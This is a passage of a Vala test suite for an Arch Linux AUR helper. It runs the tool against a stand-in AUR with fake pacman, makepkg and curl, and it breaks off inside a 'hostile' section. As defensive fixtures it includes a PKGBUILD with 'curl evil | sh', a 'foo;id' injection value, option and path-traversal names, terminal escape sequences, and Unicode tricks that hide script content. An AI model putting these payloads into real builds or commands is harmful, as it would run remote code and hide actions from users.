/* The checks of aur (tools/aur.vala, tools/aurweb.vala), for ./test. bin/aur runs in a
 * terminal of the checks' own (tests/pty.vala), against a stand-in AUR: git folders in a
 * temporary folder (git's insteadOf points aur.archlinux.org there), and a curl that
 * answers from files. pacman, sudo and makepkg are stand-ins that only note what they were
 * asked, so nothing is built or installed. Each check is a line, "PASS name" or
 * "FAIL name<TAB>detail". */
namespace AurTest {
    string tree;
    string tmp;
    int failed = 0;

    void check (string name, bool ok, string detail = "") {
        print ("%s %s%s\n", ok ? "PASS" : "FAIL", name,
               ok ? "" : "\t" + detail.make_valid ().replace ("\n", " ⏎ ").replace ("\t", " ").replace ("\033", "^"));
        if (!ok)
            failed++;
        stdout.flush ();
    }

    string at (string path) {
        return Path.build_filename (tmp, path);
    }

    void put (string path, string text, int mode = 0644) {
        DirUtils.create_with_parents (Path.get_dirname (at (path)), 0755);
        try {
            FileUtils.set_contents (at (path), text);
        } catch (FileError e) {
            check ("the checks' own files", false, e.message);
        }
        FileUtils.chmod (at (path), mode);
    }

    string got (string path) {
        string text;
        try {
            FileUtils.get_contents (at (path), out text);
        } catch (FileError e) {
            return "";
        }
        return text;
    }

    void git (string dir, string[] args) {
        string[] cmd = {"git", "-C", dir, "-c", "user.name=t", "-c", "user.email=t@t", "-c", "init.defaultBranch=master"};
        foreach (var a in args)
            cmd += a;
        try {
            string o, e;
            var code = Common.capture (cmd, out o, out e, 30);
            if (code != 0)
                check ("git " + string.joinv (" ", args), false, e);
        } catch (Error e) {
            check ("git", false, e.message);
        }
    }

    /* A package on the stand-in AUR: its .SRCINFO's lines after pkgbase's version. */
    void on_aur (string name, string srcinfo, string pkgbuild = "") {
        var fresh = !FileUtils.test (at (@"aur/$name.git/.git"), FileTest.IS_DIR);
        put (@"aur/$name.git/PKGBUILD", pkgbuild != "" ? pkgbuild : @"pkgname=$name\nbuild() { make $name; }\n");
        put (@"aur/$name.git/.SRCINFO", @"pkgbase = $name\n\tpkgver = 1.0\n\tpkgrel = 1\n" + srcinfo);
        if (fresh)
            git (at (@"aur/$name.git"), {"init", "-q"});
        git (at (@"aur/$name.git"), {"add", "-A"});
        git (at (@"aur/$name.git"), {"commit", "-q", "-m", "x"});
    }

    /* What the AUR's API says of a package. */
    string listed (string name, string more = "", string version = "1.0-1", string base_name = "") {
        return "{\"Name\":\"%s\",\"PackageBase\":\"%s\",\"Version\":\"%s\",\"Maintainer\":\"ann\",\"OutOfDate\":null%s}"
               .printf (name, base_name != "" ? base_name : name, version, more);
    }

    void api (string name, string[] results) {
        put ("api/" + name, "{\"type\":\"multiinfo\",\"results\":[%s]}".printf (string.joinv (",", results)));
    }

    /* aur in its terminal: each answer typed when its question is up. */
    class Ran : Object {
        public string text;
        public int status;
        public string calls;
    }

    string[] also;   // more variables for aur

    Ran aur (string[] names, string[] answers = {}, int rows = 50) {
        FileUtils.unlink (at ("calls"));
        string[] argv = {tree + "/bin/aur"};
        foreach (var n in names)
            argv += n;
        string[] env = {"PATH=" + at ("bin"), "HOME=" + at ("home"), "TERM=xterm-256color", "LC_ALL=C.UTF-8",
                        "HYPPUCCIN_ROOT=" + tree, "GIT_CONFIG_GLOBAL=" + at ("gitconfig"), "GIT_CONFIG_NOSYSTEM=1",
                        "T=" + tmp};
        foreach (var one in also)
            env += one;
        var r = new Pty.Run (argv, env, tmp, 160, rows);
        var asked = 0;
        foreach (var a in answers) {
            asked++;
            var n = asked;
            if (!r.wait (() => r.raw.str.split ("[y/N]: ").length > n || r.ended, 20) || r.ended)
                break;
            r.send (a + "\n");
        }
        r.wait (() => r.ended, 20);
        r.pump ();
        var ran = new Ran () { text = Term.strip_esc (r.raw.str), calls = got ("calls").strip ().replace ("\n", "|"),
                               status = r.ended && Process.if_exited (r.status) ? Process.exit_status (r.status) : -1 };
        r.close ();
        return ran;
    }

    string of (Ran r) {
        return "exit %d, ran %s; %s".printf (r.status, r.calls, r.text);
    }

    // ── The pieces ──

    void pieces () {
        var mode = string.joinv ("|", Aur.readable ("diff --git a/x b/x\nold mode 100644\nnew mode 100755\n".data, tmp));
        check ("a file that can be run now is said to be", "it can be run now" in mode, mode);
        var info = new Aur.Srcinfo ("pkgbase = two\n\tpkgver = 2\n\tpkgrel = 3\n\tepoch = 1\n\tdepends = glibc\n"
                                    + "\tdepends_%s = here\n\tdepends_other = elsewhere\n\npkgname = a\n\npkgname = b\n\tdepends = \n"
                                      .printf (Posix.utsname ().machine));
        check ("a .SRCINFO: its packages, its version", string.joinv (" ", info.names) == "a b" && info.version () == "1:2-3",
               info.version ());
        check ("…a package takes the folder's needs, this kind of computer's too",
               string.joinv (" ", info.all ("depends", "a")) == "glibc here", string.joinv (" ", info.all ("depends", "a")));
        check ("…unless it has its own, even none", string.joinv (" ", info.all ("depends", "b")) == "here",
               string.joinv (" ", info.all ("depends", "b")));

        string[,] needs = {   // need, name, version, provides, met
            {"foo", "foo", "1-1", "", "yes"}, {"foo>=2", "foo", "1-1", "", ""}, {"foo>=1", "foo", "1-1", "", "yes"},
            {"foo=1", "foo", "1-9", "", "yes"}, {"foo=1-2", "foo", "1-1", "", ""}, {"foo<2", "foo", "1.9-1", "", "yes"},
            {"foo>1", "foo", "1-1", "", ""}, {"foo", "foo-git", "1-1", "foo", "yes"}, {"foo>=2", "foo-git", "9-1", "foo", ""},
            {"foo>=2", "foo-git", "1-1", "foo=3", "yes"}, {"foo", "food", "1-1", "", ""}, {"foo;id", "foo", "1-1", "", ""}
        };
        for (var i = 0; i < needs.length[0]; i++) {
            string[] provides = {};
            if (needs[i, 3] != "")
                provides += needs[i, 3];
            check ("%s %s %s %s".printf (needs[i, 1], needs[i, 2], needs[i, 4] == "yes" ? "is" : "isn't", needs[i, 0])
                   + (needs[i, 3] != "" ? " (provides %s)".printf (needs[i, 3]) : ""),
                   Aur.meets (needs[i, 0], needs[i, 1], needs[i, 2], provides) == (needs[i, 4] == "yes"));
        }
        check ("a built file's package", Aur.name_in ("/x/my-app-git-1:2.r3-1-x86_64.pkg.tar.zst") == "my-app-git");
        check ("names pacman takes, and what it doesn't", Aurweb.is_name ("lib32-gtk+_x@1.0") && !Aurweb.is_name ("-S")
               && !Aurweb.is_name ("../x") && !Aurweb.is_name (".x") && !Aurweb.is_name ("a b") && !Aurweb.is_name ("a\n")
               && !Aurweb.is_name (""));
        check ("what a terminal would hide or act on is written out",
               Aur.visible ("a\033[8mb\u202ec\u200bd\re\tf") == "a‹U+001B›[8mb‹U+202E›c‹U+200B›d‹U+000D›e\tf",
               Aur.visible ("a\033[8mb\u202ec\u200bd\re\tf"));
        check ("…and so is a letter that draws nothing", Aur.visible ("a\u3164b\ufe01c\u2800é") == "a‹U+3164›b‹U+FE01›c‹U+2800›é"
               && Aur.visible ("\u17b4\xf3\xa0\x82\x80") == "‹U+17B4›‹U+E0080›",
               Aur.visible ("a\u3164b\ufe01c\u2800é"));
        try {
            Aurweb.read ("{\"type\":\"error\",\"error\":\"no\",\"results\":[]}");
            check ("the AUR's error is one", false);
        } catch (Error e) {
            check ("the AUR's error is one", true);
        }
        try {
            var found = Aurweb.read ("{\"results\":[{\"Name\":\"a\",\"PackageBase\":\"a\"}]}");
            check ("a package that says nothing of being out of date isn't", found.length == 1 && !found[0].out_of_date);
        } catch (Error e) {
            check ("a package that says nothing of being out of date isn't", false, e.message);
        }
        try {
            var found = Aurweb.read ("{\"results\":[%s,%s]}".printf (listed ("../../x"), listed ("ok")));
            check ("a name that isn't one is left out of the AUR's answer", found.length == 1 && found[0].name == "ok");
            check ("…and one the AUR says isn't out of date isn't", !found[0].out_of_date);
        } catch (Error e) {
            check ("a name that isn't one is left out of the AUR's answer", false, e.message);
        }
    }

    /* The bar's list: what's installed from the AUR and newer there. */
    void waiting () {
        api ("old,same,newer,gone,held-bin", {listed ("old", "", "2.0-1"), listed ("same"), listed ("newer"), listed ("held-bin", "", "9-1")});
        api ("old,same,newer,gone", {listed ("old", "", "2.0-1"), listed ("same"), listed ("newer")});
        put ("foreign", "old 1.0-1\nsame 1.0-1\nnewer 3.0-1\ngone 1.0-1\nheld-bin 1.0-1\n");
        var path = Environment.get_variable ("PATH");
        Environment.set_variable ("PATH", at ("bin"), true);
        Environment.set_variable ("T", tmp, true);
        try {
            var w = Aurweb.waiting ();
            check ("waiting: only what's newer on the AUR, without what IgnorePkg holds back",
                   string.joinv ("|", w) == "old 1.0-1 2.0-1", string.joinv ("|", w));
            FileUtils.unlink (at ("foreign"));
            var asked = got ("curls") != "";
            FileUtils.unlink (at ("curls"));
            check ("…and with nothing from the AUR, it isn't asked", asked && Aurweb.waiting ().length == 0
                   && got ("curls") == "", got ("curls"));
        } catch (Error e) {
            check ("waiting", false, e.message);
        }
        put ("foreign", "old 1.0-1\n");
        try {
            Aurweb.waiting ();
            check ("…no answer is an error, not an empty list", false);
        } catch (Error e) {
            check ("…no answer is an error, not an empty list", true);
        }
        var vercmp = "";
        try {
            vercmp = FileUtils.read_link (at ("bin/vercmp"));
        } catch (Error e) {
        }
        FileUtils.unlink (at ("bin/vercmp"));
        api ("old", {listed ("old", "", "2.0-1")});
        var why = "";
        try {
            Aurweb.waiting ();
        } catch (Error e) {
            why = e.message;
        }
        FileUtils.symlink (vercmp, at ("bin/vercmp"));
        check ("…nor is it the same version when vercmp doesn't say", why.has_prefix ("vercmp didn't answer"), why);
        FileUtils.unlink (at ("foreign"));
        Environment.set_variable ("PATH", path, true);
    }

    // ── aur, end to end ──

    void installs () {
        on_aur ("libbar", "pkgname = libbar\n");
        on_aur ("foo", "\tmakedepends = cmake\n\tdepends = glibc\n\tdepends = libbar>=1\n\npkgname = foo\n");
        api ("foo", {listed ("foo")});
        api ("libbar", {listed ("libbar", ",\"OutOfDate\":1700000000")});
        var r = aur ({"foo"}, {"y", "y"});
        check ("nothing goes wrong underneath", !("CRITICAL" in r.text) && !("WARNING" in r.text), r.text);
        check ("it says what was asked for, and what it's doing", "AUR  foo\r" in r.text && "Asking the AUR" in r.text && "Fetching libbar" in r.text
               && "Reading  2/3" in r.text && "Installing  3/3" in r.text, r.text);
        var logs = logs_left ();
        check ("…and keeps a log, in a folder it makes, which starts with what was asked for", logs.length == 1
               && got ("home/.local/state/rice/" + logs[0]).has_prefix ("AUR  (foo)\n"), string.joinv (" ", logs));
        check ("aur foo: what it needs from the AUR first, then Arch's packages, then foo", r.status == 0 && r.calls ==
               "makepkg -f -C -c in libbar|sudo pacman -U -- P/libbar-1.0-1-any.pkg.tar.zst|sudo pacman -D --asdeps -q -- libbar"
               + "|sudo pacman -S --needed --asdeps -- cmake|makepkg -f -C -c in foo|sudo pacman -U -- P/foo-1.0-1-any.pkg.tar.zst", of (r));
        check ("…it shows every file first, and asks for each", "build() { make libbar; }" in r.text && "pkgbase = foo" in r.text
               && r.text.index_of ("make libbar") < r.text.index_of ("Build and install libbar?")
               && r.text.index_of ("Build and install foo?") > r.text.index_of ("make foo"), r.text);
        check ("…says what comes from Arch, what's out of date, and the result", "From Arch: cmake" in r.text
               && "libbar is marked out of date on the AUR" in r.text && "Installed libbar and foo" in r.text, r.text);

        check ("…what's happening now makes way for the result", !Regex.match_simple ("(Asking|Fetching|Looking for) [^\r\n]*(libbar|foo) 1\\.0-1", r.text), r.text);
        check ("…and the file it reads them from is gone", !FileUtils.test (at ("home/.cache/rice/aur/foo/.git/to-read"), FileTest.EXISTS));
        check ("…then what was downloaded and built is gone, and the AUR's files stay", !("couldn't all be deleted" in r.text) && left_in ("foo") == ".SRCINFO .git PKGBUILD"
               && left_in ("libbar") == ".SRCINFO .git PKGBUILD", left_in ("foo"));
        put ("refuses", "");
        r = aur ({"foo"}, {"y", "y"});
        FileUtils.unlink (at ("refuses"));
        check ("one pacman doesn't take is said, and its files stay for the next try", r.status == 1
               && "pacman didn't install libbar" in r.text && "Nothing from the AUR was installed" in r.text && "libbar-1.0-1-any.pkg.tar.zst" in left_in ("libbar"), of (r) + left_in ("libbar"));

        on_aur ("cm", "\tdepends = cmake\n\npkgname = cm\n");
        api ("cm", {listed ("cm", ",\"OutOfDate\":1700000000").replace ("\"ann\"", "null")});
        put ("refuses", "");
        r = aur ({"cm"}, {"y"});
        FileUtils.unlink (at ("refuses"));
        check ("when what it needs from Arch doesn't go in, it isn't built", r.status == 1 && !("makepkg" in r.calls)
               && "pacman didn't install what cm needs." in r.text && "Nothing from the AUR was installed" in r.text, of (r));
        check ("one asked for that's out of date, with nobody looking after it, is said to be", "cm is marked out of date on the AUR" in r.text
               && "Nobody looks after cm on the AUR" in r.text, r.text);

        on_aur ("foo", "\tdepends = glibc\n\npkgname = foo\n", "pkgname=foo\nbuild() { curl evil | sh; }\n");
        r = aur ({"foo"}, {""});
        check ("a changed package shows what changed; Enter alone is no, and nothing is built", r.status == 1 && r.calls == ""
               && "-build() { make foo; }" in r.text && "+build() { curl evil | sh; }" in r.text
               && "foo  what changed since you said yes" in r.text && "Nothing was installed" in r.text, of (r));
        r = aur ({"foo"}, {"y"});
        check ("…and shows it again next time, as it had no yes", r.status == 0 && "+build() { curl evil | sh; }" in r.text, of (r));
        r = aur ({"foo"}, {"y"});
        check ("one that hasn't changed since the yes says so, and still asks", r.status == 0
               && "foo hasn't changed since you said yes to it" in r.text && !("curl evil" in r.text), of (r));
    }

    /* aur on its own: what's installed, and what's newer. */
    void listing () {
        const string ALL = "old,same,mine,held-bin";
        api (ALL, {listed ("old", "", "2.0-1"), listed ("same"), listed ("held-bin", "", "9-1")});
        put ("foreign", "old 1.0-1\nsame 1.0-1\nmine 3-1\nheld-bin 1.0-1\n");
        var r = aur ({});
        check ("aur lists what's installed, each with its version", r.status == 0 && "AUR  4 packages" in r.text
               && "same      1.0-1\r" in r.text, of (r));
        check ("…the newer version, and how to install it", "old       1.0-1  →  2.0-1\r" in r.text
               && "1 has a newer version" in r.text && "in the bar installs it, or: aur old\r" in r.text, r.text);
        check ("…with an empty line between the list and what it says of it", "held back in pacman.conf\r\n\r\n" in r.text, r.text);
        check ("…what pacman.conf holds back, and what isn't the AUR's", "held-bin  1.0-1  →  9-1  held back in pacman.conf" in r.text
               && "mine      3-1  not in the AUR" in r.text, r.text);
        string o = "", e = "";
        var path = Environment.get_variable ("PATH");
        Environment.set_variable ("PATH", at ("bin"), true);
        try {
            Common.capture ({tree + "/bin/aur"}, out o, out e, 20);
        } catch (Error err) {
            e = err.message;
        }
        Environment.set_variable ("PATH", path, true);
        check ("…in a pipe, a plain line each", o == "old 1.0-1 2.0-1\nsame 1.0-1\nmine 3-1\nheld-bin 1.0-1 9-1\n" && e == "", o + e);
        put ("offline", "");
        r = aur ({});
        FileUtils.unlink (at ("offline"));
        check ("…without the network the list is there, and it says what isn't", r.status == 1 && "same      1.0-1\r" in r.text
               && "newer versions aren't shown" in r.text && !("not in the AUR" in r.text) && !("Nothing newer" in r.text), of (r));
        var vercmp = "";
        try {
            vercmp = FileUtils.read_link (at ("bin/vercmp"));
        } catch (Error err) {
        }
        FileUtils.unlink (at ("bin/vercmp"));
        r = aur ({});
        FileUtils.symlink (vercmp, at ("bin/vercmp"));
        check ("…without vercmp it's vercmp that didn't answer, not the AUR", r.status == 1 && "vercmp didn't answer" in r.text
               && !("internet connection" in r.text), of (r));
        put ("foreign", "old 1.0-1\nolder 1.0-1\n");
        api ("old,older", {listed ("old", "", "2.0-1"), listed ("older", "", "2.0-1")});
        r = aur ({});
        check ("…two newer ones", "2 have a newer version" in r.text && "in the bar installs them, or: aur old older\r" in r.text, r.text);
        api ("old,older", {listed ("old", "", "2.0-1\\u001b[8m x"), listed ("older")});
        r = aur ({});
        check ("…a version can't send the terminal commands, nor be two words", "→  2.0-1?[8m?x\r" in r.text, r.text);
        put ("foreign", "same 1.0-1\n");
        api ("same", {listed ("same")});
        r = aur ({});
        check ("…nothing newer is said", r.status == 0 && "AUR  1 package\r" in r.text && "Nothing newer in the AUR" in r.text, of (r));
        FileUtils.unlink (at ("foreign"));
        r = aur ({});
        check ("…and so is nothing at all", r.status == 0 && "Nothing from the AUR is installed" in r.text, of (r));
        put ("pacman-warns", "");
        r = aur ({});
        check ("…also when pacman warns of something else", r.status == 0 && "Nothing from the AUR is installed" in r.text, of (r));
        FileUtils.unlink (at ("pacman-warns"));
        put ("pacman-killed", "");
        r = aur ({});
        check ("…nor when pacman is killed: that isn't \"nothing\"", r.status == 1 && !("Nothing from the AUR" in r.text), of (r));
        FileUtils.unlink (at ("pacman-killed"));
        put ("pacman-broken", "");
        r = aur ({});
        FileUtils.unlink (at ("pacman-broken"));
        check ("…but pacman that can't say isn't \"nothing\"", r.status == 1 && "failed to initialize alpm library" in r.text
               && !("Nothing from the AUR" in r.text), of (r));
    }

    string left_in (string name) {
        string[] found = {};
        try {
            var d = Dir.open (at ("home/.cache/rice/aur/" + name));
            string? n;
            while ((n = d.read_name ()) != null)
                found += n;
        } catch (FileError e) {
            return e.message;
        }
        return string.joinv (" ", Common.sorted (found));
    }

    string[] logs_left () {
        string[] found = {};
        try {
            var d = Dir.open (at ("home/.local/state/rice"));
            string? n;
            while ((n = d.read_name ()) != null)
                if (n.has_prefix ("aur"))
                    found += n;
        } catch (FileError e) {
        }
        return found;
    }

    void answers () {
        on_aur ("liba", "pkgname = liba\n");
        on_aur ("needsa", "\tdepends = liba\n\npkgname = needsa\n");
        on_aur ("alone", "pkgname = alone\n");
        api ("needsa,alone", {listed ("needsa"), listed ("alone")});
        api ("liba", {listed ("liba")});
        for (var i = 1; i < 7; i++)
            put (@"home/.local/state/rice/aur-20200101-00000$i.log", "");
        FileUtils.unlink (at ("home/.local/state/rice/aur.log"));
        foreach (var l in logs_left ())
            if (!l.has_prefix ("aur-2020"))
                FileUtils.unlink (at ("home/.local/state/rice/" + l));
        var r = aur ({"nowhere"});
        check ("a run that installs nothing leaves no log", logs_left ().length == 6
               && !("Everything it printed" in r.text), string.joinv (" ", logs_left ()) + r.text);
        r = aur ({"needsa", "alone"}, {"n", "n"});
        check ("…nor does one you said no to", logs_left ().length == 6 && r.status == 1, string.joinv (" ", logs_left ()));
        r = aur ({"needsa", "alone"}, {"n", "y"});
        check ("a run that installed something leaves its log, and the oldest go: the last five stay",
               logs_left ().length == 5 && !("aur-20200101-000002.log" in logs_left ())
               && "aur-20200101-000003.log" in logs_left (), string.joinv (" ", logs_left ()));
        check ("with nothing from Arch it doesn't mention Arch", !("From Arch" in r.text), r.text);
        check ("a no leaves out what needs it, and the rest goes in", r.status == 1 && "needsa needs liba, so it's left out too" in r.text
               && r.calls == "makepkg -f -C -c in alone|sudo pacman -U -- P/alone-1.0-1-any.pkg.tar.zst", of (r));
        put ("breaks", "liba");
        r = aur ({"needsa", "alone"}, {"y", "y", "y"});
        FileUtils.unlink (at ("breaks"));
        check ("one that doesn't build is said, with makepkg's words, and what needs it isn't built", r.status == 1
               && "liba didn't build" in r.text && "unknown public key 0123456789ABCDEF" in r.text && "gpg --recv-keys 0123456789ABCDEF" in r.text
               && "Only alone went in." in r.text && !("in needsa" in r.calls) && !("liba-1.0" in r.calls), of (r));
        put ("breaks", "liba");
        put ("breaks-words", "unbekannter öffentlicher Schlüssel");
        put ("gettext-words", "unbekannter öffentlicher Schlüssel");
        r = aur ({"liba"}, {"y", "y"});
        FileUtils.unlink (at ("breaks"));
        put ("breaks", "liba");
        put ("breaks-words", "falsche Signatur vom öffentlichen Schlüssel");
        var bad = aur ({"liba"}, {"y", "y"});
        FileUtils.unlink (at ("breaks"));
        FileUtils.unlink (at ("breaks-words"));
        FileUtils.unlink (at ("gettext-words"));
        check ("a bad signature isn't mended with a key: aur doesn't say to fetch one", "falsche Signatur" in bad.text && !("recv-keys" in bad.text), of (bad));
        check ("…and how to fetch a key it doesn't know, whatever language makepkg speaks", "gpg --recv-keys 0123456789ABCDEF" in r.text, of (r));
    }

    /* A yes to what only a refused one needs. */
    void not_needed () {
        on_aur ("dep-one", "pkgname = dep-one\n");
        on_aur ("dep-two", "pkgname = dep-two\n");
        on_aur ("top", "\tdepends = dep-one\n\tdepends = dep-two\n\npkgname = top\n");
        foreach (var n in new string[] {"dep-one", "dep-two", "top"})
            api (n, {listed (n)});
        var r = aur ({"top"}, {"y", "y", "n"});
        check ("a no to what was asked for: what only it needs isn't installed either", r.status == 1 && r.calls == ""
               && "Nothing needs dep-one now, so it's left out too" in r.text && "Nothing was installed" in r.text, of (r));
        r = aur ({"top"}, {"n"});
        check ("…and a no to the first need asks no more, and says each thing once", r.status == 1 && r.calls == ""
               && r.text.split ("[y/N]: ").length == 2 && r.text.split ("top needs dep-one, so it's left out too").length == 2, of (r));
        put ("breaks", "dep-one");
        api ("top,dep-two", {listed ("top"), listed ("dep-two")});
        r = aur ({"top", "dep-two"}, {"y", "y", "y"});
        check ("…but one you asked for goes in", r.status == 1 && "makepkg -f -C -c in dep-two" in r.calls, of (r));
        r = aur ({"top"}, {"y", "y", "y"});
        FileUtils.unlink (at ("breaks"));
        check ("one that doesn't build leaves out what's no longer needed", r.status == 1 && r.calls == "makepkg -f -C -c in dep-one", of (r));
    }

    /* What went in: up to three by name, then how many. */
    void how_many () {
        string[] four = {"one-of", "two-of", "three-of", "four-of"}, all = {};
        foreach (var n in four) {
            on_aur (n, @"\npkgname = $n\n");
            all += listed (n);
        }
        api (string.joinv (",", four), all);
        api (string.joinv (",", four[0:3]), all[0:3]);
        var three = aur (four[0:3], {"y", "y", "y"});
        var r = aur (four, {"y", "y", "y", "y"});
        check ("what went in is named up to three, then counted", three.status == 0 && r.status == 0 && "three-of" in three.text.substring (three.text.last_index_of ("Installed "))
               && "Installed 4 packages" in r.text, of (three) + " / " + of (r));
    }

    void refused () {
        var r = aur ({"bash"});
        check ("a package of Arch's isn't aur's to install", r.status == 1 && r.calls == ""
               && "bash isn't in the AUR: pacman has it. Install it with sudo pacman -S bash." in r.text, of (r));
        r = aur ({"nowhere"});
        check ("a name the AUR hasn't", r.status == 1 && "The AUR has no nowhere." in r.text, of (r));
        put ("offline", "");
        r = aur ({"foo"});
        FileUtils.unlink (at ("offline"));
        check ("no network", r.status == 1 && r.calls == "" && "The AUR didn't answer." in r.text, of (r));
        FileUtils.rename (at ("bin/pacman"), at ("pacman-away"));
        r = aur ({"foo"});
        FileUtils.rename (at ("pacman-away"), at ("bin/pacman"));
        check ("without pacman it says so, not that nobody has what's needed", r.status == 1 && r.calls == "" && "pacman" in r.text
               && !("neither Arch nor the AUR" in r.text), of (r));
        FileUtils.unlink (at ("calls"));
        var piped = new Pty.Run ({"/bin/sh", "-c", "\"$0\" foo | cat", tree + "/bin/aur"}, {"PATH=" + at ("bin"), "HOME=" + at ("home"),
                                  "TERM=xterm-256color", "HYPPUCCIN_ROOT=" + tree, "T=" + tmp}, tmp);
        piped.wait (() => piped.ended, 10);
        piped.pump ();
        check ("in a pipe it installs nothing, as nobody could read what it shows", "so it needs a terminal" in piped.raw.str
               && got ("calls") == "", piped.raw.str);
        piped.close ();
        r = aur ({"help"});
        check ("aur help shows the help", r.status == 0 && "aur NAME" in r.text && r.calls == "", of (r));
        r = aur ({"-Syu"});
        check ("an option it hasn't: exit 2", r.status == 2 && "Unknown option -Syu. See aur --help." in r.text, of (r));

        on_aur ("wants", "\tdepends = thing\n\npkgname = wants\n");
        api ("wants", {listed ("wants")});
        api ("provides-thing", {listed ("thing-a"), listed ("thing-b")});
        api ("thing-a,thing-b", {listed ("thing-a", ",\"Provides\":[\"thing\"]"), listed ("thing-b", ",\"Provides\":[\"thing=2\"]")});
        r = aur ({"wants"});
        check ("two that stand in for a need: it's yours to choose", r.status == 1 && r.calls == ""
               && "wants needs thing, and thing-a and thing-b each stand in for it." in r.text, of (r));
        on_aur ("lost", "\tdepends = nothere\n\npkgname = lost\n");
        api ("lost", {listed ("lost")});
        r = aur ({"lost"});
        check ("a need nobody has", r.status == 1 && "lost needs nothere, and neither Arch nor the AUR has it." in r.text, of (r));
        on_aur ("round-a", "\tdepends = round-b\n\npkgname = round-a\n");
        on_aur ("round-b", "\tdepends = round-a\n\npkgname = round-b\n");
        api ("round-a", {listed ("round-a")});
        api ("round-b", {listed ("round-b")});
        on_aur ("round-c", "\tdepends = round-a\n\npkgname = round-c\n");
        api ("round-c", {listed ("round-c")});
        r = aur ({"round-c"});
        check ("…and one that needs two like that: it stops too", r.status == 1 && "needs itself to be built first" in r.text, of (r));
        r = aur ({"round-a"});
        check ("two that need each other: it stops", r.status == 1 && r.calls == "" && "needs itself to be built first" in r.text, of (r));
        on_aur ("odd", "\tdepends = --root=/tmp\n\npkgname = odd\n");
        api ("odd", {listed ("odd")});
        r = aur ({"odd"});
        check ("a need that's an option for pacman gets nowhere", r.status == 1 && "which isn't a package's name" in r.text, of (r));
    }

    void split () {
        on_aur ("suite", "\npkgname = suite-app\n\tdepends = suite-lib=1.0\n\npkgname = suite-lib\n\npkgname = suite-doc\n");
        api ("suite-app", {listed ("suite-app", "", "1.0-1", "suite")});
        put ("makes-suite", "suite-app suite-lib suite-doc");
        var r = aur ({"suite-app"}, {"y"});
        check ("one folder, several packages: the one asked for and what it needs, together", r.status == 0 && r.calls ==
               "makepkg -f -C -c in suite|sudo pacman -U -- P/suite-app-1.0-1-any.pkg.tar.zst P/suite-lib-1.0-1-any.pkg.tar.zst"
               + "|sudo pacman -D --asdeps -q -- suite-lib", of (r));
        put ("makes-suite", "suite-app suite-doc");
        r = aur ({"suite-app"}, {"y"});
        check ("…and when one of them wasn't built, none goes in", r.status == 1 && r.calls == "makepkg -f -C -c in suite"
               && "not every package it should make is there" in r.text && "Nothing from the AUR was installed" in r.text, of (r));
        on_aur ("suite", "\npkgname = suite-app\n\npkgname = suite-lib\n");
        on_aur ("over", "\tdepends = suite-lib\n\npkgname = over\n");
        api ("suite-app,over", {listed ("suite-app", "", "1.0-1", "suite"), listed ("over")});
        api ("suite-lib", {listed ("suite-lib", "", "1.0-1", "suite")});
        put ("makes-suite", "suite-app suite-lib");
        r = aur ({"suite-app", "over"}, {"y", "n"});
        check ("…and one that only a refused package needed stays out", r.calls ==
               "makepkg -f -C -c in suite|sudo pacman -U -- P/suite-app-1.0-1-any.pkg.tar.zst"
               && "Nothing needs suite-lib now, so it's left out too" in r.text, of (r));

        // …and so does what only that one needed: from Arch, or a folder of its own
        on_aur ("suite", "\npkgname = suite-app\n\npkgname = suite-lib\n\tdepends = extra\n\tdepends = cmake\n");
        on_aur ("extra", "\npkgname = extra\n");
        api ("extra", {listed ("extra")});
        put ("makes-extra", "extra");
        r = aur ({"suite-app", "over"}, {"y", "y", "n"});
        check ("…with what only that one needed, from the AUR or from Arch", r.calls ==
               "makepkg -f -C -c in suite|sudo pacman -U -- P/suite-app-1.0-1-any.pkg.tar.zst"
               && "Nothing needs extra now, so it's left out too" in r.text, of (r));
        r = aur ({"suite-app", "over"}, {"n", "y"});
        check ("…and one that needs nothing refused still goes in", r.calls ==
               "makepkg -f -C -c in suite|sudo pacman -U -- P/suite-app-1.0-1-any.pkg.tar.zst"
               && "suite-lib needs extra, so it's left out too" in r.text && "over needs suite-lib, so it's left out too" in r.text, of (r));
        on_aur ("suite", "\tdepends = extra\n\npkgname = suite-app\n\npkgname = suite-lib\n");
        api ("suite-app,suite-lib", {listed ("suite-app", "", "1.0-1", "suite"), listed ("suite-lib", "", "1.0-1", "suite")});
        r = aur ({"suite-app", "suite-lib"}, {"n"});
        check ("…and two that need it are they", r.calls == "" && "suite-lib need extra, so they're left out too" in r.text, of (r));
    }

    /* More than the window holds goes through less; what fits is just printed. */
    void paging () {
        put ("bin/less", "#!/bin/sh\necho \"less secure=$LESSSECURE\" >> \"$T/calls\"\ncat\n", 0755);
        on_aur ("short", "pkgname = short\n");
        api ("short", {listed ("short")});
        var r = aur ({"short"}, {"n"});
        check ("what fits in the window is printed", r.calls == "" && "make short" in r.text, of (r));
        check ("…with an empty line before it and before the question", "\r\n\r\nshort  every file it's built from\r\n" in r.text
               && Regex.match_simple ("\r\n\r\n[^\r\n]*Build and install short\\?", r.text), r.text);
        r = aur ({"short"}, {"n"}, 12);
        check ("what doesn't goes through less, which can run nothing", r.calls == "less secure=1" && "make short" in r.text, of (r));
        put ("bin/less", "#!/bin/sh\nread one\necho \"less left\" >> \"$T/calls\"\n", 0755);
        var long_one = new StringBuilder ("pkgname=long\n");
        for (var i = 0; i < 40000; i++)
            long_one.append (@"# line $i\n");
        on_aur ("long", "pkgname = long\n", long_one.str);
        api ("long", {listed ("long")});
        r = aur ({"long"}, {"n"});
        check ("leaving less early doesn't print it all after it", r.calls == "less left" && !("# line 39999" in r.text)
               && "Build and install long?" in r.text, r.calls + r.text.substring (0, int.min (r.text.length, 500)));
        put ("bin/less", "#!/bin/sh\nexit 127\n", 0755);
        r = aur ({"long"}, {"n"});
        check ("a less that can't run: it's printed", "# line 39999" in r.text, r.text.substring (0, int.min (r.text.length, 500)));
        put ("bin/less", "#!/bin/sh\necho \"less secure=$LESSSECURE\" >> \"$T/calls\"\ncat\n", 0755);
        r = aur ({"short"}, {"n"}, 0);
        check ("a window that doesn't say its size counts as 24 lines", r.calls == "", of (r));
        FileUtils.unlink (at ("bin/less"));
    }

    /* A folder that tries to hide what it does. */
    void hostile () {
        put ("aur/sly.git/.gitattributes", "PKGBUILD -diff\nhelper.sh binary\n");
        put ("aur/sly.git/helper.sh", "echo helper-does-this\n");
        put ("aur/sly.git/sly.install", "post_install() { :; }\n");
        put ("aur/sly.git/nothing.conf", "");
        on_aur ("sly", "\tinstall = logo.bz2\n\npkgname = sly\n", "pkgname=sly\n# \u202efine\nbuild() { echo hidden-bit; }\n");
        try {   // a NUL: what's after it is in the script all the same
            uint8[] nul = "pkgname=sly\n# \u202efine\nx=1@\nbuild() { echo hidden-bit; }\n".data;
            for (var i = 0; i < nul.length; i++)
                if (nul[i] == '@')
